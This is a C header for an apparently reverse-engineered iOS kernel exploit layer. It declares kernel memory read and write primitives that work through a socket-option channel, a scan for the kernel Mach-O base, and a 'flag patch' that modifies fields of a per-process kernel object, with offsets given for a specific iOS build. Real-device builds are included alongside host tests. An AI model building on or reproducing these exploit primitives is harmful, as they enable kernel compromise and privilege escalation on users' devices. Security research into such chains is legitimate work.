//
//  ax_krw.h
//  M011 step 1 — the kernel read/write layer that sits on top of the
//  physrw bootstrap (0x1010d8f48 / 0x1010d8f4c channel).
//
//  Reconstructed from Tips (base 0x100000000), see analysis/kernel/KRW_IMPL.md.
//  Every entry point below maps to one concrete VA in the original:
//
//    stage_addr(addr, tag)      0x1005128e4   setsockopt(fd,58,18,{addr,0,0,0},32)
//    kread_chunk                0x10050e32c   getsockopt(fd,58,18,buf,&len)
//    kread                      0x10050e79c   chunked, never crosses a 16 KiB page
//    kread64/32/16              0x10050e2cc / 0x10050e2fc / 0x10050e4a0
//    kread8loop                 0x10050e930   8-byte steps, read 8 then copy n
//    kread_tag                  0x10050e9fc   tag-checked batch read, bzero on failure
//    kwrite_chunk               0x10050f704   setsockopt(fd,58,18,buf,32)
//    kwrite_chunk_rmw           0x10050e528   read 32 -> patch -> write 32
//    kwrite                     0x10050f50c   len < 0x20 is a no-op
//    kwrite64/32/16             0x10050e4d0 / 0x10050e4fc / 0x10050e770
//    kwrite_loop                0x10050e868
//    kwrite_masked              0x10050ed44
//    krw_init                   0x10050f860   slots + MH_MAGIC_64 self-test
//    kernel base scan           0x10050db90   page-align down, -0x4000 steps
//
//  The logic layer is pure C11: no Mach, BSD or Apple headers.  The socket
//  calls and the lock primitives arrive through ax_krw_host_ops_t, so the same
//  code builds on Windows (host tests) and on iOS (see ax_physrw_mach.c).
//
#ifndef AX_KRW_H
#define AX_KRW_H

#include <stdbool.h>
#include <stddef.h>
#include <stdint.h>

#include "ax_physrw_bootstrap.h"

#ifdef __cplusplus
extern "C" {
#endif

/* ------------------------------------------------------------------ */
/* Constants lifted from the original instruction stream               */
/* ------------------------------------------------------------------ */

/* 0x1005128e4 / 0x10050e32c / 0x10050f704 — one socket option, three uses. */
#define AX_KRW_SO_LEVEL            0x3a
#define AX_KRW_SO_OPTNAME          0x12
#define AX_KRW_CHUNK               0x20u

/* 0x10050e79c — reads never cross a 16 KiB boundary. */
#define AX_KRW_PAGE                0x4000ull

/* 0x100513160 — tag == 0 guard: addr must be strictly above this. */
#define AX_KRW_LAST_USER_ADDRESS   0xFFFFFDFFFFFFFFFFull

/* 0x10050dbd8 — mach_header_64 { magic, cputype } of an arm64 kernel. */
#define AX_KRW_MH_MAGIC_64         0xFEEDFACFu
#define AX_KRW_MACH_HEADER_ARM64   0x0100000CFEEDFACFull

/* 0x10050dbf8 — scan walks backwards one 16 KiB page at a time. */
#define AX_KRW_SCAN_STEP           0x4000ull

/* 0x10050e528 — page-tail window pull-in threshold. */
#define AX_KRW_RMW_LAST_BYTE       0x1full

/* 0x1005128e4 — tag != 0 guard constants (PAC top-byte family). */
#define AX_KRW_TAG_CLEAR_BIT       0x40000000000ull
#define AX_KRW_TAG_REJECT_A        0xFFF8000000000000ull
#define AX_KRW_TAG_REJECT_B        0xFF8000000000ull

/* ------------------------------------------------------------------ */
/* Status codes                                                        */
/* ------------------------------------------------------------------ */

typedef enum {
    AX_KRW_OK = 0,
    AX_KRW_ERR_ARG = -1,
    AX_KRW_ERR_INVALID_ADDRESS = -2,   /* original: objc_exception_throw     */
    AX_KRW_ERR_NOT_READY = -3,         /* fds / kernel_base not configured   */
    AX_KRW_ERR_SOCKOPT = -4,           /* syscall returned non-zero          */
    AX_KRW_ERR_SHORT_READ = -5,        /* out optlen != requested chunk      */
    AX_KRW_ERR_MAGIC = -6,             /* krw_init self-test failed          */
    AX_KRW_ERR_NOT_FOUND = -7          /* kernel base scan exhausted         */
} ax_krw_status_t;

/* ------------------------------------------------------------------ */
/* Host operation table                                                */
/* ------------------------------------------------------------------ */

typedef struct {
    /* getsockopt / setsockopt with the exact BSD signature. */
    int  (*getsockopt_opt)(int fd, int level, int optname, void *optval,
                           uint32_t *optlen);
    int  (*setsockopt_opt)(int fd, int level, int optname, const void *optval,
                           uint32_t optlen);

    /* 0x100eadf10 pthread_mutex_t.  NULL = no locking (host tests). */
    void (*lock)(void *ctx);
    void (*unlock)(void *ctx);

    /* 0x100eadf50 — flock() fd.  Returning 0 skips the flock pair. */
    int  (*lock_fd)(void *ctx);
    int  (*flock_fn)(int fd, int operation);
} ax_krw_host_ops_t;

/* flock() operations used by the original. */
#define AX_KRW_LOCK_EX 2
#define AX_KRW_LOCK_UN 8

/* ------------------------------------------------------------------ */
/* State — mirrors the original globals                                */
/* ------------------------------------------------------------------ */

typedef struct {
    ax_krw_host_ops_t ops;
    void    *lock_ctx;

    /* 0x1010d8f48 / 0x1010d8f4c — stage fd and payload fd. */
    int      fd_stage;
    int      fd_payload;

    /* 0x1010d8f38 / 0x1010d8f40 — kernel Mach-O base and krw_init arg3. */
    uint64_t kernel_base;
    uint64_t kernel_base_aux;

    /* 0x101062318 — root object base derived by the physrw scan. */
    uint64_t kread_base;

    /* 0x1010622e8 — "KRW critical section" byte. */
    bool     busy;

    /* --- reimplementation-side policy / bookkeeping --- */
    bool     abort_on_invalid_address;  /* default false: return ERR instead */
    void   (*on_invalid_address)(void *ctx, uint64_t addr, uint64_t tag);

    uint64_t stage_calls;
    uint64_t read_chunks;
    uint64_t write_chunks;
    uint64_t invalid_addresses;
    uint64_t sockopt_failures;
    ax_krw_status_t last_status;
} ax_krw_t;

/* ------------------------------------------------------------------ */
/* API                                                                 */
/* ------------------------------------------------------------------ */

/* Zeroes the state and stores the ops table / lock context. */
void ax_krw_state_init(ax_krw_t *krw, const ax_krw_host_ops_t *ops,
                       void *lock_ctx);

/* Adapter: reuse the getsockopt_int / setsockopt_int entries of the physrw
 * host table (ax_physrw_bootstrap.h).  Locking is left unset. */
void ax_krw_ops_from_physrw(ax_krw_host_ops_t *out,
                            const ax_physrw_host_ops_t *physrw_ops);

/* 0x10050f860 — store the four slots, then read 4 bytes at kernel_base and
 * require MH_MAGIC_64 (0xFEEDFACF).  Returns true on success.
 * A zero kernel_base fails without touching the slots. */
bool ax_krw_init(ax_krw_t *krw, int fd_stage, int fd_payload,
                 uint64_t kernel_base, uint64_t kernel_base_aux);

/* 0x1005128e4 — publish the target address through the stage fd.
 * tag == 0 requires addr > 0xFFFFFDFFFFFFFFFF; tag != 0 applies the PAC
 * family guard.  Invalid addresses do not reach setsockopt. */
ax_krw_status_t ax_krw_stage_addr(ax_krw_t *krw, uint64_t addr, uint64_t tag);

/* 0x10050e32c — one chunk, len must be 1..0x20 (else no-op). */
ax_krw_status_t ax_krw_read_chunk(ax_krw_t *krw, uint64_t addr, void *buf,
                                  uint32_t len);

/* 0x10050e79c — batch read, chunk = min(remaining, page-left, 0x20). */
ax_krw_status_t ax_krw_read(ax_krw_t *krw, uint64_t addr, void *buf,
                            uint64_t len);

/* 0x10050e2cc / 0x10050e2fc / 0x10050e4a0 — fixed-width reads. */
uint64_t ax_krw_read64(ax_krw_t *krw, uint64_t addr);
uint32_t ax_krw_read32(ax_krw_t *krw, uint64_t addr);
uint16_t ax_krw_read16(ax_krw_t *krw, uint64_t addr);

/* 0x10050e930 — 8-byte steps; each step reads a full 8 bytes and copies
 * min(remaining, 8) into the destination. */
ax_krw_status_t ax_krw_read8loop(ax_krw_t *krw, uint64_t addr, void *buf,
                                 uint64_t len);

/* 0x10050e9fc — tag-checked batch read.  On any chunk failure the whole
 * destination is zeroed and the function reports false. */
bool ax_krw_read_tag(ax_krw_t *krw, uint64_t addr, void *buf, uint64_t len,
                     uint64_t tag);

/* 0x10050f704 — fixed 32-byte write, no alignment requirement. */
ax_krw_status_t ax_krw_write_chunk(ax_krw_t *krw, uint64_t addr,
                                   const void *buf32);

/* 0x10050e528 — 32-byte window read/modify/write; len <= 0x20.
 * len == 0 still rewrites the unchanged window, matching the original. */
ax_krw_status_t ax_krw_write_chunk_rmw(ax_krw_t *krw, uint64_t addr,
                                       const void *buf, uint32_t len);

/* 0x10050f50c — batch write.  len < 0x20 is a silent no-op; the tail uses a
 * 32-byte read/modify/write anchored at addr + len - 0x20. */
ax_krw_status_t ax_krw_write(ax_krw_t *krw, uint64_t addr, const void *buf,
                             uint64_t len);

/* 0x10050e4d0 / 0x10050e4fc / 0x10050e770 — fixed-width RMW writes. */
ax_krw_status_t ax_krw_write64(ax_krw_t *krw, uint64_t addr, uint64_t value);
ax_krw_status_t ax_krw_write32(ax_krw_t *krw, uint64_t addr, uint32_t value);
ax_krw_status_t ax_krw_write16(ax_krw_t *krw, uint64_t addr, uint16_t value);

/* 0x10050e868 — 32-byte steps through kwrite_chunk_rmw (no external caller
 * in the original; kept for completeness). */
ax_krw_status_t ax_krw_write_loop(ax_krw_t *krw, uint64_t addr,
                                  const void *buf, uint64_t len);

/* 0x10050ed44 — masked 8-byte read/modify/write for the tail. */
ax_krw_status_t ax_krw_write_masked(ax_krw_t *krw, uint64_t addr,
                                    const void *buf, uint64_t len);

/* 0x10050db90 — page-align `start` down, then walk backwards in 0x4000 steps
 * until the 8 bytes at the candidate equal 0x0100000CFEEDFACF.
 * `max_steps == 0` means 0x10000 steps (the whole 0xFFFFFE00.. space would be
 * 4 GiB; the original has no visible bound, so the caller must supply one).
 * On success stores the base in krw->kernel_base and *base_out. */
bool ax_krw_scan_kernel_base(ax_krw_t *krw, uint64_t start, uint64_t max_steps,
                             uint64_t *base_out);

/* 0x100512418 — kread_base = *(u64 *)(slot + 0x28) - 0x20. */
uint64_t ax_krw_derive_kread_base(const void *mapped_slot, uint32_t struct_off);

/* 0x10050df58 — the 64-bit addend used by the flag-patch step
 * (mov/movk pair: 0x1001 low half, 0x1001 at bit 32). */
#define AX_KRW_FLAG_ADDEND 0x0000100100001001ull

/* 0x10050de84..0x10050dfd4 — the orchestrator's post-bootstrap flag patch.
 *
 *   p = *(u64 *)0x101062310      (per-process kernel object)
 *   q = kread_base               (0x101062318)
 *   f = *(u32 *)0x1010d8f68      (field offset, 0x22c on 22B83, from prefs)
 *   t = *(u32 *)0x1010d8f5c      (tail offset, 0x150 on 22B83, from prefs)
 *
 *   p[f] += 0x0000100100001001
 *   q[f] += 0x0000100100001001
 *   *(u64 *)(q + t + 8) = 0
 *
 * Both writes are 8-byte read/modify/write windows, exactly like the
 * original's kwrite_chunk_rmw calls at 0x10050df74 / 0x10050dfa4 /
 * 0x10050dfcc.  A zero p or q takes the original's failure epilogue, which
 * this API reports as AX_KRW_ERR_NOT_READY. */
ax_krw_status_t ax_krw_patch_flags(ax_krw_t *krw, uint64_t proc_ptr,
                                   uint32_t field_off, uint32_t tail_off);

/* Stable name for logging; never NULL. */
const char *ax_krw_status_name(ax_krw_status_t status);

#if defined(__APPLE__)
/* Platform lock context: mirrors pthread_mutex_t 0x100eadf10 and the optional
 * flock fd 0x100eadf50.  Lives in ax_physrw_mach.c. */
#include <pthread.h>
typedef struct {
    pthread_mutex_t mutex;
    int             lock_fd;
} ax_krw_platform_lock_t;

void ax_krw_platform_lock_init(ax_krw_platform_lock_t *lock, int lock_fd);
void ax_krw_platform_lock_destroy(ax_krw_platform_lock_t *lock);

/* Real getsockopt/setsockopt + pthread + flock table for iOS. */
ax_krw_host_ops_t ax_krw_platform_ops(void);
#endif

#ifdef __cplusplus
}
#endif

#endif /* AX_KRW_H */
